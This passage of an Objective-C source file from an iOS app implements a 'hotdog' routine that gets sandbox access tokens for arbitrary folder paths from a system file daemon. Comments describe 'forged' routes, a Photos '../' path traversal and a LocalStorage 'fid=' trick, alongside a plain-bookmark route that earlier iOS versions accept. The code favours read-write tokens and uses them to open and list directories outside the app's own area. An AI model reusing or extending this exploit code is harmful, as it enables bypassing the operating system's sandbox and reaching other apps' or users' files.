        if (outError) *outError = [NSString stringWithFormat:@"LocalStorage fid=%llu refused", ino];
        return handle;
    }
    if (!wq_hd_openable(canonical)) {
        if (outError) *outError = [NSString stringWithFormat:@"fid=%llu token didn't open the path", ino];
        wq_hd_release(handle);
        // The remembered number may belong to a folder that was since
        // removed and made again: forget it, so the next try looks it up
        // instead of failing the same way until the app is restarted.
        NSRecursiveLock *lock = wq_hd_lock();
        [lock lock];
        [gHDKnownInodes removeObjectForKey:canonical];
        [lock unlock];
        return -5;
    }
    if (outReadWrite) *outReadWrite = readWrite;
    return handle;
}

// The daemon can resolve a plain bookmark of a path it can reach even when we
// cannot make a FileProvider identifier for it. On iOS 15-17 this needs no
// carrier at all; from iOS 18 it is refused for the container paths.
static int64_t wq_hd_try_plain(NSString *canonical, NSString **outError, BOOL *outReadWrite)
{
    if (outReadWrite) *outReadWrite = NO;
    NSData *bm = nil;
    NSError *e = nil;
    if (!wq_hd_bookmark_for(canonical, &bm, &e) || !bm.length) {
        if (outError) *outError = [NSString stringWithFormat:@"bookmark failed (%@ %ld)", e.domain, (long)e.code];
        return -4;
    }
    NSData *scope = nil;
    NSString *path = nil;
    if (!wq_hd_resolve_bookmark(bm, &path, &scope, 8.0, outError)) return -4;
    BOOL readWrite = wq_hd_scope_read_write(scope);
    int64_t handle = wq_hd_consume_scope(scope);
    if (handle < 0) {
        if (outError) *outError = @"token could not be consumed";
        return -5;
    }
    if (!wq_hd_openable(canonical)) {
        if (outError) *outError = @"plain bookmark token didn't open the path";
        wq_hd_release(handle);
        return -5;
    }
    if (outReadWrite) *outReadWrite = readWrite;
    return handle;
}

NSString *wq_hotdog_identity_problem(void)
{
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    NSString *problem = gHDIdentityProblem;
    [lock unlock];
    return problem;
}

BOOL wq_hotdog_service_refused(void)
{
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    BOOL refused = gHDServiceRefused;
    [lock unlock];
    return refused;
}

WQHotdogServiceState wq_hotdog_probe_service(NSTimeInterval *seconds, NSString **detail)
{
    if (seconds) *seconds = 0;
    if (detail) *detail = nil;
    wq_hd_load_frameworks();
    NSData *selfBM = nil;
    if (!wq_hd_bookmark_for(NSTemporaryDirectory() ?: NSHomeDirectory(), &selfBM, NULL) || !selfBM.length) {
        if (detail) *detail = @"could not bookmark the app's own folder";
        return WQHotdogServiceUnknown;
    }
    CFAbsoluteTime start = CFAbsoluteTimeGetCurrent();
    void *connection = NULL;
    NSString *error = nil;
    NSInteger code = 0;
    // A connection of its own, closed again: the one grants use is untouched.
    BOOL ok = wq_hd_probe_connection(selfBM, &connection, &error, &code);
    // Not after a timeout: a second three-second wait says nothing new.
    if (!ok && code != -1001) ok = wq_hd_probe_connection(selfBM, &connection, &error, &code);
    if (seconds) *seconds = CFAbsoluteTimeGetCurrent() - start;
    if (ok) {
        wq_hd_close_connection(connection);
        return WQHotdogServiceAnswering;
    }
    if (detail) *detail = error;
    if (code == -1001) return WQHotdogServiceNotAnswering;
    if ([error hasPrefix:@"NSCocoaErrorDomain"] && (code == 4097 || code == 4099)) return WQHotdogServiceNotRunning;
    if ([error hasPrefix:@"NSPOSIXErrorDomain"] && code == EPERM) return WQHotdogServiceRefusing;
    return WQHotdogServiceUnknown;
}

BOOL wq_hotdog_plain_bookmark_available(void)
{
    return WQHotdogPlainBookmarkAvailableForVersion(NSProcessInfo.processInfo.operatingSystemVersion.majorVersion);
}

BOOL wq_hotdog_available(void)
{
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    BOOL connected = gHDConnected;
    [lock unlock];
    if (connected) return YES;
    NSString *error = nil;
    BOOL ok = wq_hd_connect(&error);
    return ok;
}

int64_t wq_hotdog_token_ex(NSString *path, BOOL *outReadWrite)
{
    if (outReadWrite) *outReadWrite = NO;
    NSString *canonical = wq_hd_norm(path);
    if (!wq_hotdog_supports(canonical)) return -1;
    if (wq_hd_path_recently_failed(canonical)) return -4;

    int64_t handle = -1;
    int64_t readFallback = -1;
    NSString *readFallbackRoute = nil;
    NSString *photosError = nil, *fidError = nil, *plainError = nil;
    if (!wq_hd_connect(NULL)) {
        wq_hd_note_failure(canonical);
        return -2;
    }
    // The forged routes (Photos "../", LocalStorage fid=) need a carrier. The
    // plain bookmark doesn't: on iOS 15/16/17 the daemon resolves it with no
    // carrier at all, so it is always tried. Without a carrier, skip the
    // forged routes instead of failing each one per folder (a device log on
    // iOS 27.0.1 showed 1,154 such failures with Prefer hotd0g).
    BOOL carrier = wq_hd_carrier(NULL, NULL);
    // Every route is tried until one yields a read-write token (the Python
    // script's hd_grant keeps looking for one); an openable read-only token is
    // kept as fallback instead of stopping there.
    #define WQ_HD_ACCEPT(h, isRW, label) do { \
        int64_t _h = (h); \
        if (_h >= 0) { \
            if (isRW) { \
                if (readFallback >= 0) wq_hd_release(readFallback); \
                readFallback = -1; readFallbackRoute = nil; \
                handle = _h; \
                if (outReadWrite) *outReadWrite = YES; \
                wq_hd_route = (label); \
                goto hd_grant_success; \
            } \
            if (readFallback < 0) { readFallback = _h; readFallbackRoute = (label); } \
            else wq_hd_release(_h); \
        } \
    } while (0)

    NSString *wq_hd_route = carrier ? @"forged" : @"plain bookmark, no carrier";
    if (carrier) {
        BOOL rw = NO;
        int64_t h = wq_hd_try_photos(canonical, &photosError, &rw);
        WQ_HD_ACCEPT(h, rw, @"photos");
        rw = NO;
        h = wq_hd_try_fid(canonical, &fidError, &rw);
        WQ_HD_ACCEPT(h, rw, @"fid");
    } else {
        photosError = fidError = @"no carrier";
    }
    {
        BOOL rw = NO;
        int64_t h = wq_hd_try_plain(canonical, &plainError, &rw);
        WQ_HD_ACCEPT(h, rw, carrier ? @"plain bookmark" : @"plain bookmark, no carrier");
    }
    #undef WQ_HD_ACCEPT

    if (readFallback >= 0) {
        handle = readFallback;
        wq_hd_route = readFallbackRoute ?: @"read-only";
    }
    if (handle >= 0) {
hd_grant_success:;
        wq_hd_set_status([NSString stringWithFormat:@"active (%@)", canonical.lastPathComponent ?: canonical]);
        // A resolved-path mismatch is not fatal (the token can cover the
        // parent); the openable check above is what decides.
        // One line per folder buried the rest of the Log (1,430 of 1,462
        // lines on an iPad listing): log the first grant, then a count.
        static NSUInteger granted;
        NSRecursiveLock *lock = wq_hd_lock();
        [lock lock];
        NSUInteger count = ++granted;
        [lock unlock];
        NSString *route = wq_hd_route.length ? [NSString stringWithFormat:@" (%@)", wq_hd_route] : @"";
        if (count == 1) wq_log(@"hotdog: granted %@%@", canonical, route);
        else if (count % 500 == 0) wq_log(@"hotdog: %lu folders granted (latest %@%@)", (unsigned long)count, canonical, route);
        return handle;
    }
    wq_hd_note_failure(canonical);
    NSString *detail = [NSString stringWithFormat:@"grant failed for %@ (photos=%@, fid=%@, plain=%@)",
                        canonical, photosError ?: @"skip", fidError ?: @"skip", plainError ?: @"skip"];
    if (!carrier) {
        // The same failure for every folder: log the first and then a count.
        static NSUInteger failedWithoutCarrier;
        NSRecursiveLock *lock = wq_hd_lock();
        [lock lock];
        NSUInteger count = ++failedWithoutCarrier;
        [lock unlock];
        wq_hd_set_status(WQLocalized(@"no FileProvider carrier, and the plain bookmark route is refused on this iOS version; choose a folder under On My iPhone in hotd0g Local Setup"));
        if (count == 1) wq_log(@"hotdog: %@", detail);
        else if (count % 500 == 0) wq_log(@"hotdog: %lu grants failed without a carrier (latest %@)", (unsigned long)count, canonical);
        return -4;
    }
    wq_hd_set_status(detail);
    wq_log(@"hotdog: %@", detail);
    return handle < 0 ? handle : -4;
}

int64_t wq_hotdog_token(NSString *path)
{
    return wq_hotdog_token_ex(path, NULL);
}
NSArray<NSString *> *wq_hotdog_list_dir(NSString *path)
{
    NSString *canonical = wq_hd_norm(path);
    if (!wq_hotdog_supports(canonical)) return nil;
    int64_t handle = -1;
    DIR *dir = opendir(canonical.fileSystemRepresentation);
    if (!dir) {
        handle = wq_hotdog_token(canonical);
        if (handle < 0) return nil;
        dir = opendir(canonical.fileSystemRepresentation);
        if (!dir) { wq_hd_release(handle); return nil; }
    }
    NSUInteger skipped = 0;
    int readError = 0;
    NSArray<NSString *> *names = wq_hd_read_names(dir, &skipped, &readError);
    closedir(dir);
    if (handle >= 0) wq_hd_release(handle);
    if (skipped) wq_log(@"hotdog: %lu name(s) in %@ aren't valid UTF-8 and are not listed", (unsigned long)skipped, canonical);
    if (readError) {
        // A partial listing would look complete: report it as failed.
        wq_log(@"hotdog: listing %@ stopped: %s", canonical, strerror(readError));
        return nil;
    }
    return wq_hd_child_paths(canonical, names);
}

#else   // macOS / simulator: the regression fixtures only exercise the blob code.

static void *wq_hd_take_connection(void) { return NULL; }
static void wq_hd_close_connection(void *connection) { (void)connection; }

BOOL wq_hotdog_entitled(void) { return NO; }

BOOL wq_hotdog_plain_bookmark_available(void)
{
    return WQHotdogPlainBookmarkAvailableForVersion(NSProcessInfo.processInfo.operatingSystemVersion.majorVersion);
}

BOOL wq_hotdog_available(void) { return NO; }
BOOL wq_hotdog_service_refused(void) { return gHDServiceRefused; }
NSString *wq_hotdog_identity_problem(void) { return gHDIdentityProblem; }
WQHotdogServiceState wq_hotdog_probe_service(NSTimeInterval *seconds, NSString **detail)
{
    if (seconds) *seconds = 0;
    if (detail) *detail = @"not on a device";
    return WQHotdogServiceUnknown;
}

int64_t wq_hotdog_token_ex(NSString *path, BOOL *outReadWrite)
{
    if (outReadWrite) *outReadWrite = NO;
    (void)path;
    return -2;
}
int64_t wq_hotdog_token(NSString *path) { return wq_hotdog_token_ex(path, NULL); }

NSArray<NSString *> *wq_hotdog_list_dir(NSString *path) { (void)path; return nil; }

#endif
